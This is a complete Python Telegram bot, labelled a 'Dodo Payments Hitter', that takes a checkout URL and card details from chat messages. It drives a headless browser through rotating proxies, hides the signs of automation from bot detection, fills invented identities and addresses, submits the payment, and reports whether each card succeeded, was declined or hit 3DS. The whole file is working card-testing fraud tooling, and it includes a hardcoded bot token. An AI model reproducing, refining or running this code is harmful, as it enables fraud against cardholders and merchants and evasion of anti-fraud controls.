#!/usr/bin/env python3
"""
Dodo Payments Telegram Hitter — FIXED for both Two-Step + Minimal
"""

import asyncio
import base64
import json
import logging
import os
import random
import re
from concurrent.futures import ThreadPoolExecutor
from typing import Optional, Dict, Any, Tuple

from playwright.async_api import async_playwright, Page, Browser, Locator
import telebot
from telebot import apihelper
from telebot.types import Message

# ────────────────────────────────────────────────
# CONFIG
# ────────────────────────────────────────────────
BOT_TOKEN = "9113937229:AAFPW_AzD6WTp_zFtv9CJ3Lo-7MLvBVIdMA"
PROXY_DB = "proxy_pool.json"

apihelper.SESSION_TIME_TO_LIVE = 5 * 60

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("dodo")

executor = ThreadPoolExecutor(max_workers=3)

# ────────────────────────────────────────────────
# PROXY
# ────────────────────────────────────────────────
def load_proxies():
    if not os.path.exists(PROXY_DB): return []
    try:
        with open(PROXY_DB, "r") as f: return json.load(f)
    except Exception: return []

def save_proxies(proxies):
    with open(PROXY_DB, "w") as f: json.dump(proxies, f, indent=4)

def get_random_proxy():
    proxies = load_proxies()
    return random.choice(proxies) if proxies else None

def format_proxy_for_playwright(proxy_url):
    if not proxy_url: return None
    try:
        if "@" in proxy_url:
            scheme, rest = proxy_url.split("://")
            auth, server = rest.split("@")
            user, pwd = auth.split(":")
            return {"server": f"{scheme}://{server}", "username": user, "password": pwd}
        else:
            return {"server": proxy_url}
    except Exception:
        return None

# ────────────────────────────────────────────────
# IDENTITY
# ────────────────────────────────────────────────
FIRST_NAMES = ["James","Olivia","Liam","Emma","Noah","Ava","Mateo","Sofia","Lucas","Isabella","Arjun","Priya","Omar","Fatima","Hiro","Yuki","Luca","Giulia","Pierre","Chloe","Wei","Mei","Raj","Ananya","Carlos","Elena","Ethan","Mia","Benjamin","Charlotte"]
LAST_NAMES = ["Smith","Johnson","Williams","Brown","Garcia","Martinez","Lee","Kim","Patel","Sharma","Ali","Hassan","Tanaka","Sato","Rossi","Ferrari","Dubois","Laurent","Müller","Schmidt","Singh","Chen","Rodriguez","Nguyen","Wilson","Anderson","Taylor","Thomas","Moore","Jackson"]
EMAIL_DOMAINS = ["gmail.com","outlook.com","proton.me","yahoo.com","icloud.com"]

COUNTRY_NAMES = {"US":"United States","GB":"United Kingdom","CA":"Canada","DE":"Germany","FR":"France","IN":"India","AU":"Australia"}
PHONE_PREFIX = {"US":"+1","CA":"+1","GB":"+44","DE":"+49","FR":"+33","IN":"+91","AU":"+61"}

COUNTRY_DATA = {
    "US": {"name":"United States","cities":["New York","Los Angeles","Chicago","Houston","Phoenix","Philadelphia","San Antonio","San Diego","Dallas","San Jose"],"states":["NY","CA","TX","FL","IL","PA","OH","GA","NC","MI","NJ","VA","WA","AZ","MA","TN","IN","MO","MD","WI"],"postal_fmt":"us_zip"},
    "GB": {"name":"United Kingdom","cities":["London","Manchester","Birmingham","Leeds","Liverpool","Glasgow","Edinburgh","Bristol","Sheffield","Newcastle"],"states":["Greater London","Greater Manchester","West Midlands","West Yorkshire","Merseyside","Tyne and Wear","South Yorkshire"],"postal_fmt":"uk_postcode"},
    "CA": {"name":"Canada","cities":["Toronto","Vancouver","Montreal","Calgary","Ottawa","Edmonton","Winnipeg","Quebec City","Hamilton","Halifax"],"states":["ON","QC","BC","AB","MB","SK","NS","NB","NL","PE"],"postal_fmt":"ca_postal"},
    "DE": {"name":"Germany","cities":["Berlin","Munich","Hamburg","Frankfurt","Cologne","Stuttgart","Düsseldorf","Dortmund","Essen","Leipzig"],"states":["Berlin","Bayern","Hamburg","Hessen","Nordrhein-Westfalen","Baden-Württemberg","Niedersachsen","Sachsen"],"postal_fmt":"de_plz"},
    "FR": {"name":"France","cities":["Paris","Lyon","Marseille","Toulouse","Nice","Nantes","Strasbourg","Montpellier","Bordeaux","Lille"],"states":["Île-de-France","Auvergne-Rhône-Alpes","Occitanie","Nouvelle-Aquitaine","Hauts-de-France","Grand Est"],"postal_fmt":"fr_code"},
    "IN": {"name":"India","cities":["Mumbai","Delhi","Bangalore","Hyderabad","Chennai","Kolkata","Pune","Ahmedabad","Jaipur","Lucknow"],"states":["Maharashtra","Delhi","Karnataka","Telangana","Tamil Nadu","West Bengal","Gujarat","Rajasthan","Uttar Pradesh"],"postal_fmt":"in_pin"},
    "AU": {"name":"Australia","cities":["Sydney","Melbourne","Brisbane","Perth","Adelaide","Gold Coast","Canberra","Newcastle","Wollongong","Hobart"],"states":["NSW","VIC","QLD","WA","SA","TAS","ACT","NT"],"postal_fmt":"au_postcode"},
}

def generate_postal(country: str) -> str:
    fmt = COUNTRY_DATA.get(country, {}).get("postal_fmt", "us_zip")
    if fmt == "us_zip": return f"{random.randint(10000, 99999)}"
    if fmt == "uk_postcode":
        L = "ABCDEFGHJKLMNPRSTUVWXYZ"; L2 = "ABDEFGHJLNPQRSTUWXYZ"
        return f"{random.choice(L)}{random.randint(1,9)}{random.choice(L)} {random.randint(1,9)}{random.choice(L2)}{random.choice(L2)}"
    if fmt == "ca_postal":
        L = "ABCEGHJKLMNPRSTVXY"; L2 = "ABCEGHJKLMNPRSTVWXYZ"
        return f"{random.choice(L)}{random.randint(0,9)}{random.choice(L2)} {random.randint(0,9)}{random.choice(L2)}{random.randint(0,9)}"
    if fmt == "de_plz": return f"{random.randint(10000, 99999)}"
    if fmt == "fr_code": return f"{random.randint(0, 99999):05d}"
    if fmt == "in_pin": return f"{random.randint(100000, 999999)}"
    if fmt == "au_postcode": return f"{random.randint(1000, 9999)}"
    return f"{random.randint(10000, 99999)}"

def generate_phone(country: str) -> str:
    prefix = PHONE_PREFIX.get(country, "+1")
    if country in ("US","CA"): return f"{prefix}{random.randint(2000000000, 9999999999)}"
    if country == "GB": return f"{prefix}{random.randint(7000000000, 7999999999)}"
    if country == "DE": return f"{prefix}{random.randint(1500000000, 1799999999)}"
    if country == "FR": return f"{prefix}{random.randint(600000000, 799999999)}"
    if country == "IN": return f"{prefix}{random.randint(6000000000, 9999999999)}"
    if country == "AU": return f"{prefix}{random.randint(400000000, 499999999)}"
    return f"{prefix}{random.randint(2000000000, 9999999999)}"

def generate_identity(country: str = "US") -> Dict[str, str]:
    first = random.choice(FIRST_NAMES)
    last  = random.choice(LAST_NAMES)
    digits = random.randint(10, 9999)
    email = f"{first.lower()}.{last.lower()}{digits}@{random.choice(EMAIL_DOMAINS)}"
    street = f"{random.randint(1,9999)} {random.choice(['Main','Oak','Maple','Cedar','Pine','Elm','Washington','Lake','Hill','Park','River','Sunset'])} {random.choice(['St','Ave','Rd','Blvd','Ln','Dr','Way','Ct'])}"
    data = COUNTRY_DATA.get(country, COUNTRY_DATA["US"])
    return {
        "first": first, "last": last, "full_name": f"{first} {last}",
        "email": email, "street": street,
        "city": random.choice(data["cities"]),
        "state": random.choice(data["states"]),
        "postal": generate_postal(country),
        "country": country,
        "phone": generate_phone(country)
    }

# ────────────────────────────────────────────────
# PARSER
# ────────────────────────────────────────────────
def parse_message(text: str) -> Tuple[Optional[Dict], Optional[str]]:
    text = text.strip()
    url_match = re.search(r'https?://[^\s<>"\']+', text)
    if not url_match: return None, "No checkout URL found"
    url = url_match.group(0).rstrip(".,;)")
    card_match = re.search(r'\b(\d[\d \-]{11,22}\d)\b', text)
    if not card_match: return None, "No card number found"
    card = re.sub(r'\D', '', card_match.group(1))
    if not (13 <= len(card) <= 19): return None, f"Card length invalid ({len(card)})"
    rest = text.replace(card_match.group(1), " ")
    month = year = None
    exp_match = re.search(r'\b(\d{1,2})\s*[/\-\s]\s*(\d{2,4})\b', rest)
    if exp_match:
        month = exp_match.group(1).zfill(2)
        y = exp_match.group(2)
        year = y if len(y) == 4 else "20" + y
    else:
        for t in re.findall(r'\b(\d{1,4})\b', rest):
            if month is None and 1 <= int(t) <= 12: month = t.zfill(2)
            elif year is None and ((len(t)==4 and 2020<=int(t)<=2040) or (len(t)==2 and 20<=int(t)<=40)):
                year = t if len(t)==4 else "20" + t
    cvv = None
    consumed = {month, year, year[-2:] if year else None}
    for tok in re.findall(r'\b(\d{3,4})\b', rest):
        if tok not in consumed and tok != card[-4:]:
            cvv = tok
            break
    email_match = re.search(r'[\w.\-]+@[\w.\-]+\.\w+', text)
    email = email_match.group(0) if email_match else None
    if not month or not year or not cvv:
        return None, f"Missing fields — month={month} year={year} cvv={cvv}"
    return {"url":url,"card":card,"month":month,"year":year,"cvv":cvv,"email":email}, None

# ────────────────────────────────────────────────
# PLAYWRIGHT HELPERS
# ────────────────────────────────────────────────
async def human_type(locator, text: str):
    try:
        await locator.click(timeout=3000)
        await locator.fill("")
        for ch in str(text):
            await locator.type(ch, delay=random.randint(25, 55))
    except Exception:
        try:
            await locator.fill(str(text))
        except Exception:
            pass

async def find_first_visible(page: Page, selectors: list, timeout: int = 1500) -> Optional[Locator]:
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=timeout):
                return loc
        except Exception:
            continue
    return None

async def find_first_visible_any_frame(page: Page, selectors: list, timeout: int = 1500):
    frames = [page.main_frame] + [f for f in page.frames if f != page.main_frame]
    for frame in frames:
        for sel in selectors:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=timeout):
                    return frame, loc
            except Exception:
                continue
    return None, None

async def fill_any_frame_human(page: Page, selectors: list, value: str, timeout: int = 3500) -> bool:
    loc = await find_first_visible(page, selectors, 1000)
    if loc:
        try:
            await human_type(loc, value)
            return True
        except Exception:
            pass
    frame, loc = await find_first_visible_any_frame(page, selectors, timeout)
    if not loc:
        return False
    try:
        tag = await loc.evaluate("el => el.tagName.toLowerCase()")
        if tag == "select":
            try:
                await loc.select_option(label=value)
            except Exception:
                await loc.select_option(value=value)
        else:
            await human_type(loc, value)
        return True
    except Exception:
        return False

async def force_fill(page: Page, selectors: list, value: str, label: str, retries: int = 4) -> bool:
    for attempt in range(retries):
        # main page
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if await loc.is_visible(timeout=1200):
                    await loc.click(force=True)
                    await loc.fill("")
                    await loc.fill(str(value))
                    await asyncio.sleep(0.15)
                    await loc.evaluate("""(el, val) => {
                        el.focus();
                        el.value = val;
                        el.dispatchEvent(new Event('input', { bubbles: true }));
                        el.dispatchEvent(new Event('change', { bubbles: true }));
                        el.dispatchEvent(new KeyboardEvent('keydown', { bubbles: true }));
                        el.dispatchEvent(new KeyboardEvent('keyup', { bubbles: true }));
                        el.dispatchEvent(new Event('blur', { bubbles: true }));
                    }""", str(value))
                    await asyncio.sleep(0.35)
                    val = await loc.input_value()
                    if val and len(val.strip()) >= 2:
                        log.info(f"{label} filled → {val[:40]}")
                        return True
            except Exception:
                continue

        # frames
        for frame in page.frames:
            for sel in selectors:
                try:
                    loc = frame.locator(sel).first
                    if await loc.is_visible(timeout=800):
                        await loc.click(force=True)
                        await loc.fill("")
                        await loc.fill(str(value))
                        await loc.evaluate("""(el, val) => {
                            el.focus();
                            el.value = val;
                            el.dispatchEvent(new Event('input', { bubbles: true }));
                            el.dispatchEvent(new Event('change', { bubbles: true }));
                            el.dispatchEvent(new Event('blur', { bubbles: true }));
                        }""", str(value))
                        await asyncio.sleep(0.3)
                        val = await loc.input_value()
                        if val and len(val.strip()) >= 2:
                            log.info(f"{label} filled via frame → {val[:40]}")
                            return True
                except Exception:
                    continue

        log.info(f"{label} not ready, attempt {attempt+1}/{retries}")
        await asyncio.sleep(1.0)
    log.warning(f"{label} FAILED")
    return False

async def set_country(page: Page, code: str) -> bool:
    country_sels = [
        'select[autocomplete="country"]',
        'select[name*="country" i]',
        'select[id*="country" i]',
        'button[aria-label*="country" i]',
        'div[role="combobox"]',
    ]
    loc = await find_first_visible(page, country_sels, 1500)
    if not loc:
        _, loc = await find_first_visible_any_frame(page, country_sels, 1500)
        if not loc:
            return False
    label = COUNTRY_NAMES.get(code, code)
    try:
        await loc.select_option(label=label)
        return True
    except Exception:
        pass
    try:
        await loc.select_option(value=code)
        return True
    except Exception:
        pass
    try:
        options = await loc.evaluate("el => Array.from(el.options).map(o => ({v: o.value, t: (o.textContent || '').trim()}))")
        for opt in options:
            if opt["t"].lower() == label.lower() or opt["t"].lower() == code.lower():
                await loc.select_option(value=opt["v"])
                return True
    except Exception:
        pass
    return False

async def has_visible_error(page: Page) -> bool:
    error_sels = [
        '[role="alert"]', '[class*="error" i]', '[class*="decline" i]',
        '[class*="invalid" i]', '[class*="failed" i]',
        '[data-testid*="error" i]', '.Toastify__toast--error',
        'text="Address is required"', 'text="Payment Failed"', 'text="Your card was declined"'
    ]
    for frame in page.frames:
        for sel in error_sels:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=300):
                    return True
            except Exception:
                continue
    return False

async def close_overlays(page: Page):
    try:
        for _ in range(3):
            await page.keyboard.press("Escape")
            await asyncio.sleep(0.1)
    except Exception:
        pass
    await asyncio.sleep(0.2)

# ────────────────────────────────────────────────
# MODE DETECTION
# ────────────────────────────────────────────────
async def detect_mode(page: Page) -> str:
    # Two-step indicators
    cont = await find_first_visible(page, [
        'button:has-text("Continue to Payment")',
        'button:has-text("Continue")',
        'button#step1',
        'text="Billing address"',
        'text="Address Line"',
    ], 1200)

    # Minimal / single page indicators
    card_visible = await find_first_visible(page, [
        'input[autocomplete="cc-number"]',
        'input[placeholder*="card number" i]',
        'text="Card information"',
        'button:has-text("Pay now")',
        'button:has-text("Pay Now")',
    ], 1000)

    if cont and not card_visible:
        return "two_step"
    if card_visible:
        return "minimal"
    return "two_step"  # default safe

# ────────────────────────────────────────────────
# FILL CONTACT + ADDRESS (TWO-STEP)
# ────────────────────────────────────────────────
async def fill_two_step_contact_address(page: Page, identity: Dict[str, str]):
    log.info("Filling two-step Contact + Address...")

    # Full Name
    await force_fill(page, [
        'input[name="fullName"]',
        'input[autocomplete="name"]',
        'input[placeholder*="Full Name" i]',
        'input[placeholder*="Name" i]',
    ], identity["full_name"], "FullName")

    # Email
    await force_fill(page, [
        'input[name="email"]',
        'input[type="email"]',
        'input[autocomplete="email"]',
        'input[placeholder*="email" i]',
    ], identity["email"], "Email")

    # Phone (optional)
    await force_fill(page, [
        'input[type="tel"]',
        'input[autocomplete="tel"]',
        'input[name*="phone" i]',
    ], identity.get("phone", ""), "Phone")

    # Country
    await set_country(page, identity.get("country", "US"))
    await asyncio.sleep(1.0)

    # Address Line
    await force_fill(page, [
        'input[name="addressLine"]',
        'input[placeholder="Address Line"]',
        'input[autocomplete="address-line1"]',
        'input[placeholder*="Address" i]',
    ], identity["street"], "AddressLine")

    await close_overlays(page)
    await asyncio.sleep(1.8)

    # Trigger fields
    try:
        await page.keyboard.press("Tab")
        await asyncio.sleep(0.3)
        await page.keyboard.press("Tab")
        await asyncio.sleep(0.5)
    except Exception:
        pass

    # City / State / Zip with patience
    await force_fill(page, [
        'input[name="city"]',
        'input[placeholder="City"]',
        'input[autocomplete="address-level2"]',
        'input[placeholder*="City" i]',
    ], identity["city"], "City", retries=5)

    await force_fill(page, [
        'input[name="state"]',
        'input[placeholder="State"]',
        'input[autocomplete="address-level1"]',
        'input[placeholder*="State" i]',
    ], identity["state"], "State", retries=5)

    await force_fill(page, [
        'input[name="zipCode"]',
        'input[placeholder="Zip Code"]',
        'input[autocomplete="postal-code"]',
        'input[placeholder*="Zip" i]',
        'input[placeholder*="Postal" i]',
    ], identity["postal"], "Zip", retries=5)

    await close_overlays(page)
    await asyncio.sleep(0.6)

# ────────────────────────────────────────────────
# FILL MINIMAL (single page)
# ────────────────────────────────────────────────
async def fill_minimal(page: Page, identity: Dict[str, str]):
    log.info("Filling minimal layout...")

    # Email
    await force_fill(page, [
        'input[name="email"]',
        'input[type="email"]',
        'input[autocomplete="email"]',
        'input[placeholder*="email" i]',
    ], identity["email"], "Email")

    # Full name (Billing Information)
    await force_fill(page, [
        'input[name="fullName"]',
        'input[autocomplete="name"]',
        'input[placeholder*="Full Name" i]',
        'input[placeholder*="Name" i]',
        'input[name*="name" i]',
    ], identity["full_name"], "FullName")

    # Country
    await set_country(page, identity.get("country", "US"))
    await asyncio.sleep(0.8)

    # Zip only (minimal)
    await force_fill(page, [
        'input[name="zipCode"]',
        'input[placeholder="Zip Code"]',
        'input[autocomplete="postal-code"]',
        'input[placeholder*="Zip" i]',
        'input[placeholder*="Postal" i]',
        'input[name*="zip" i]',
        'input[name*="postal" i]',
    ], identity["postal"], "Zip", retries=4)

# ────────────────────────────────────────────────
# CARD METHOD + FIELDS
# ────────────────────────────────────────────────
async def ensure_card_method_selected(page: Page) -> bool:
    quick = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
        'input[name*="cardnumber" i]',
    ]
    if await find_first_visible(page, quick, 800):
        return True
    _, loc = await find_first_visible_any_frame(page, quick, 800)
    if loc:
        return True

    log.info("Selecting Card method...")

    strategies = [
        'label:has-text("Card")',
        'div:has-text("Card") >> input[type="radio"]',
        'button:has-text("Card")',
        '[role="button"]:has-text("Card")',
        'div[role="button"]:has-text("Card")',
        'div:has-text("Card"):has(svg)',
        'div[class*="rounded"]:has-text("Card")',
        'text=Card >> xpath=..',
    ]
    for sel in strategies:
        try:
            locs = page.locator(sel)
            cnt = await locs.count()
            for i in range(min(cnt, 5)):
                loc = locs.nth(i)
                if await loc.is_visible(timeout=700):
                    box = await loc.bounding_box()
                    if box and box["width"] > 30:
                        await loc.click(force=True)
                        log.info(f"Clicked Card → {sel}")
                        await asyncio.sleep(1.8)
                        if await find_first_visible(page, quick, 1500):
                            return True
        except Exception:
            continue
    return False

async def fill_card_fields(page: Page, card: str, month: str, year: str, cvv: str) -> bool:
    log.info("Filling Card fields...")
    await asyncio.sleep(1.2)
    await ensure_card_method_selected(page)
    await asyncio.sleep(1.5)

    card_sels = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[name*="cardnumber" i]',
        'input[name*="card-number" i]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
        'input[placeholder*="1234" i]',
        'input[placeholder*="••••" i]',
        'input[inputmode="numeric"][maxlength="19"]',
        'input[inputmode="numeric"][maxlength="16"]',
        '#cardNumber',
    ]

    card_ok = False
    for attempt in range(1, 9):
        if attempt in (3, 5, 7):
            await ensure_card_method_selected(page)
            await asyncio.sleep(1.2)

        card_ok = await fill_any_frame_human(page, card_sels, card, timeout=3500)
        if card_ok:
            log.info(f"Card number filled on attempt {attempt}")
            break

        # deep scan
        try:
            for frame in page.frames:
                inputs = frame.locator("input")
                count = await inputs.count()
                for i in range(min(count, 25)):
                    inp = inputs.nth(i)
                    try:
                        vis = await inp.is_visible(timeout=120)
                        if not vis:
                            continue
                        ph = (await inp.get_attribute("placeholder") or "").lower()
                        nm = (await inp.get_attribute("name") or "").lower()
                        ac = (await inp.get_attribute("autocomplete") or "").lower()
                        ml = await inp.get_attribute("maxlength") or ""
                        if ("cc-number" in ac or "cardnumber" in nm or "card-number" in nm or
                            ("card" in ph and "number" in ph) or "1234" in ph or "••••" in ph or
                            ml in ("16", "19")):
                            await human_type(inp, card)
                            log.info(f"Card filled via deep scan (attempt {attempt})")
                            card_ok = True
                            break
                    except Exception:
                        continue
                if card_ok:
                    break
        except Exception:
            pass

        if card_ok:
            break
        log.info(f"Card field not ready, retry {attempt}/8...")
        await asyncio.sleep(1.3)

    if not card_ok:
        return False

    # Expiry
    exp_value = f"{month}/{year[-2:]}"
    await fill_any_frame_human(page, [
        'input[autocomplete="cc-exp"]',
        'input[data-elements-stable-field-name="cardExpiry"]',
        'input[placeholder*="MM" i]',
        'input[placeholder*="MM / YY" i]',
        'input[placeholder*="MM/YY" i]',
        'input[name*="expir" i]',
    ], exp_value, timeout=3000)

    # CVC
    await fill_any_frame_human(page, [
        'input[autocomplete="cc-csc"]',
        'input[data-elements-stable-field-name="cardCvc"]',
        'input[placeholder*="CVC" i]',
        'input[placeholder*="CVV" i]',
        'input[name*="cvc" i]',
        'input[name*="cvv" i]',
    ], cvv, timeout=2500)

    return True

# ────────────────────────────────────────────────
# MAIN HITTER
# ────────────────────────────────────────────────
async def hit_checkout(data: Dict[str, str]) -> Dict[str, Any]:
    url = data["url"]
    card = data["card"]
    month = data["month"]
    year = data["year"]
    cvv = data["cvv"]
    forced_email = data.get("email")

    result = {
        "status": "ERROR", "url": url, "snippet": "", "screenshot_b64": None,
        "mode": "unknown", "identity": {}, "country": "US", "error": None, "proxy": "None"
    }

    proxy_url = get_random_proxy()
    proxy_dict = format_proxy_for_playwright(proxy_url)
    if proxy_dict:
        result["proxy"] = proxy_url

    browser = None
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(
                headless=True,
                args=["--disable-blink-features=AutomationControlled", "--no-sandbox",
                      "--disable-dev-shm-usage", "--disable-infobars", "--window-size=1280,900"]
            )
            context = await browser.new_context(
                viewport={"width": 1280, "height": 900},
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
                locale="en-US",
                timezone_id="America/New_York",
                proxy=proxy_dict
            )
            await context.add_init_script(
                "Object.defineProperty(navigator, 'webdriver', { get: () => undefined });"
                "Object.defineProperty(navigator, 'plugins', { get: () => [1,2,3,4,5] });"
                "Object.defineProperty(navigator, 'languages', { get: () => ['en-US','en'] });"
                "window.chrome = { runtime: {} };"
            )
            page = await context.new_page()

            log.info(f"Hitting {url} via proxy: {proxy_url if proxy_url else 'Direct'}")
            await page.goto(url, wait_until="domcontentloaded", timeout=60000)
            await asyncio.sleep(3.8)

            identity = generate_identity("US")
            if forced_email:
                identity["email"] = forced_email
            result["identity"] = identity
            log.info("Identity generated.")

            mode = await detect_mode(page)
            result["mode"] = mode
            log.info(f"Detected mode: {mode}")

            if mode == "two_step":
                await fill_two_step_contact_address(page, identity)

                log.info("Clicking Continue to Payment...")
                await close_overlays(page)
                await asyncio.sleep(0.4)

                clicked = False
                for sel in [
                    'button:has-text("Continue to Payment")',
                    'button:has-text("Continue")',
                    'button#step1',
                    'button[type="submit"]:has-text("Continue")',
                ]:
                    try:
                        loc = page.locator(sel).first
                        if await loc.is_visible(timeout=2000):
                            await loc.click(force=True, timeout=8000)
                            log.info(f"Continue clicked → {sel}")
                            clicked = True
                            break
                    except Exception:
                        continue

                if clicked:
                    log.info("Waiting for payment step...")
                    await asyncio.sleep(2.5)
                    for wait_sel in [
                        'text="Card"',
                        'text="Cash App"',
                        'text="Pay now"',
                        'text="Card information"',
                        'input[autocomplete="cc-number"]',
                    ]:
                        try:
                            await page.wait_for_selector(wait_sel, timeout=6000)
                            log.info(f"Payment step ready → {wait_sel}")
                            break
                        except Exception:
                            continue
                    await asyncio.sleep(2.0)

            else:  # minimal
                await fill_minimal(page, identity)

            # Fill card (common)
            card_filled = await fill_card_fields(page, card, month, year, cvv)
            if not card_filled:
                result["error"] = "Card field not found after all retries"
                try:
                    result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode()
                except Exception:
                    pass
                return result

            log.info("Card details filled successfully")

            # Submit
            log.info("Submitting Payment...")
            original_url = page.url
            submit_sels = [
                'button:has-text("Pay Now")',
                'button:has-text("Pay now")',
                'button:has-text("Pay Now →")',
                'button:has-text("Pay")',
                'button[type="submit"]',
            ]
            submit_loc = await find_first_visible(page, submit_sels, 2500)
            if not submit_loc:
                _, submit_loc = await find_first_visible_any_frame(page, submit_sels, 2000)

            clicked = False
            if submit_loc:
                try:
                    async with page.expect_navigation(timeout=12000, wait_until="domcontentloaded"):
                        await submit_loc.click(force=True)
                    log.info("Pay clicked + navigation")
                    clicked = True
                except Exception:
                    pass
                if not clicked:
                    try:
                        await submit_loc.scroll_into_view_if_needed()
                        await asyncio.sleep(0.3)
                        await submit_loc.click(force=True, timeout=5000)
                        log.info("Pay force-clicked")
                        clicked = True
                    except Exception:
                        pass
                if not clicked:
                    try:
                        await submit_loc.evaluate("el => el.click()")
                        log.info("Pay JS-clicked")
                        clicked = True
                    except Exception:
                        pass

            if not clicked:
                try:
                    await page.keyboard.press("Enter")
                    log.info("Pressed Enter as last resort")
                except Exception:
                    pass

            await asyncio.sleep(3.5)

            # Result detection
            log.info("Waiting for payment result...")
            final_status = "UNKNOWN"
            final_snippet = "No clear success/decline detected"

            for i in range(18):
                await asyncio.sleep(1.5)
                current_url = page.url
                body_text = ""
                try:
                    body_text = await page.inner_text("body")
                except Exception:
                    pass
                body_lower = body_text.lower()

                if any(w in body_lower for w in [
                    "3ds", "3-d secure", "3d secure", "verify your", "authentication required",
                    "complete authentication", "challenge", "otp", "one-time password",
                    "secure code", "bank verification"
                ]):
                    final_status = "3DS"
                    final_snippet = "3DS / authentication required"
                    break

                if any(w in body_lower for w in [
                    "thank you", "payment successful", "payment complete", "order confirmed",
                    "payment received", "successfully paid", "transaction successful",
                    "payment has been processed", "your payment was successful",
                    "payment approved", "order placed", "receipt", "confirmation"
                ]):
                    final_status = "SUCCESS"
                    final_snippet = "Payment successful"
                    break

                if await has_visible_error(page) or any(w in body_lower for w in [
                    "payment failed", "your card was declined", "card was declined",
                    "status: failed", "status: × failed", "looks like something went wrong",
                    "declined", "do not honor", "insufficient funds", "invalid card",
                    "transaction failed", "unable to process", "try another card",
                    "card not supported", "expired card", "incorrect cvc", "invalid cvv",
                    "error processing payment", "please contact your bank"
                ]):
                    final_status = "DECLINED"
                    final_snippet = "Card declined / Payment Failed"
                    break

                if current_url != original_url:
                    low_url = current_url.lower()
                    if any(x in low_url for x in ["success", "thank", "complete", "confirm", "receipt"]):
                        final_status = "SUCCESS"
                        final_snippet = "Success URL detected"
                        break
                    if not any(x in low_url for x in ["checkout", "session", "payment", "pay"]):
                        final_status = "SUCCESS"
                        final_snippet = "Redirected after payment"
                        break

                try:
                    pay_visible = await page.locator('button:has-text("Pay now"), button:has-text("Pay Now"), button:has-text("Pay")').first.is_visible(timeout=400)
                except Exception:
                    pay_visible = False

                if not pay_visible and i >= 5:
                    if not await has_visible_error(page) and not any(w in body_lower for w in ["processing", "please wait"]):
                        final_status = "SUCCESS"
                        final_snippet = "Pay button gone (likely success)"
                        break

                if i in (4, 8, 12) and final_status == "UNKNOWN":
                    snippet = body_text[:140].replace("\n", " ").strip()
                    log.info(f"Still waiting... body: {snippet}")

            result["status"] = final_status
            result["snippet"] = final_snippet
            log.info(f"Final status: {final_status} | {final_snippet}")

            try:
                result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode()
            except Exception:
                pass

            return result

    except Exception as e:
        log.exception("hit_checkout exception")
        result["error"] = str(e)[:200]
        return result
    finally:
        if browser:
            try:
                await browser.close()
            except Exception:
                pass

# ────────────────────────────────────────────────
# TELEGRAM
# ────────────────────────────────────────────────
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

def format_result(res: Dict[str, Any]) -> str:
    status = res.get("status", "ERROR")
    mode = res.get("mode", "?")
    identity = res.get("identity", {})
    email = identity.get("email", "—")
    err = res.get("error") or res.get("snippet") or ""
    proxy = res.get("proxy", "None")
    lines = [f"<b>{status}</b> | <code>{mode}</code>", f"Email: <code>{email}</code>"]
    if err:
        lines.append(f"Info: {err[:180]}")
    lines.append(f"Proxy: <code>{proxy[:40] if proxy else 'Direct'}</code>")
    return "\n".join(lines)

@bot.message_handler(commands=["start", "help"])
def cmd_start(message: Message):
    bot.reply_to(message, "Dodo Hitter — Both modes fixed\n\nSend checkout URL + card + exp + cvv")

@bot.message_handler(commands=["proxy"])
def cmd_proxy(message: Message):
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(message, f"Proxies: {len(load_proxies())}")
        return
    action = parts[1].strip()
    if action.startswith("add "):
        url = action[4:].strip()
        proxies = load_proxies()
        if url not in proxies:
            proxies.append(url)
            save_proxies(proxies)
        bot.reply_to(message, f"Added. Total: {len(proxies)}")
    elif action == "clear":
        save_proxies([])
        bot.reply_to(message, "Cleared.")

@bot.message_handler(func=lambda m: True)
def handle_message(message: Message):
    text = message.text or ""
    data, err = parse_message(text)
    if err:
        bot.reply_to(message, f"Parse error: {err}")
        return

    status_msg = bot.reply_to(message, f"Hitting ... {data['card'][-4:]}")

    def _run():
        return asyncio.run(hit_checkout(data))

    def _callback(fut):
        try:
            res = fut.result()
            text_out = format_result(res)
            try:
                bot.edit_message_text(text_out, message.chat.id, status_msg.message_id)
            except Exception:
                try:
                    bot.send_message(message.chat.id, text_out)
                except Exception:
                    pass
            if res.get("screenshot_b64") and res.get("status") in ("ERROR", "DECLINED", "UNKNOWN"):
                try:
                    import io
                    img = base64.b64decode(res["screenshot_b64"])
                    bot.send_photo(message.chat.id, io.BytesIO(img), caption=f"{res.get('status')} | {res.get('mode')}")
                except Exception:
                    pass
        except Exception as e:
            try:
                bot.edit_message_text(f"ERROR: {str(e)[:140]}", message.chat.id, status_msg.message_id)
            except Exception:
                pass

    fut = executor.submit(_run)
    fut.add_done_callback(_callback)

if __name__ == "__main__":
    log.info("Dodo Hitter bot starting (both modes fixed)...")
    bot.infinity_polling(timeout=60, long_polling_timeout=30)
